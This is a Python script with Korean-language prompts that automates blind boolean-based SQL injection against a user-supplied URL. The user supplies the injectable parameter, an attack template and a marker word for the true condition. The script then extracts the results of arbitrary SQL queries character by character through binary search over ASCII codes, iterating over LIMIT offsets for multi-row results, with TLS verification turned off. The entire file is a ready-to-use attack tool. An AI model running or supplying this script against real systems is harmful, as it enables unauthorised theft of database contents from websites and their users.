import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

URL = input("URL: ")
method = int(input("GET[0], POST[1]: "))
include = int(input("미포함[0], 포함[1]: "))
cookie = {'PHPSESSID': 'YOUR_SESSION_ID'}

key = "params"
if (method):
    key = "data"
keyvalue = input(key + " 값: ")
format = input("공격 포맷: ")
word = input("참조건에 포함/미포함 되는 단어: ")


def send(payload):
    param = {keyvalue: payload}
    if (method):
        return requests.post(URL, data=param, verify=False, cookies=cookie)
    return requests.get(URL, params=param, verify=False, cookies=cookie)


def extract(base_format):
    for substr_idx in range(1, 50 + 1):
        substr_format = base_format.replace("), 1", "), " + str(substr_idx))

        if (include ^ (word in send(substr_format).text)):
            break

        min = 33
        max = 126

        while (True):
            half = (min + max) // 2

            upper_format = substr_format.replace(">0", ">" + str(half))
            upper_res = send(upper_format)

            equal_format = upper_format.replace(">", "=")
            equal_res = send(equal_format)

            if ((not include) ^ (word in equal_res.text)):
                print(chr(half), end="", flush=True)
                break
            elif ((not include) ^ (word in upper_res.text)):
                min = half + 1
            else:
                max = half - 1


while (True):
    SQL = input("실행할 SQL문: ")
    new_format = format.replace("SQL", SQL)
    print("[Searching...]")

    if ("limit" in SQL):
        for limit_idx in range(0, 50 + 1):
            limit_format = new_format.replace("t 0", "t " + str(limit_idx))

            if (include ^ (word in send(limit_format).text)):
                break

            extract(limit_format)
            print("")
        print("")

    else:
        extract(new_format)
        print("\n")
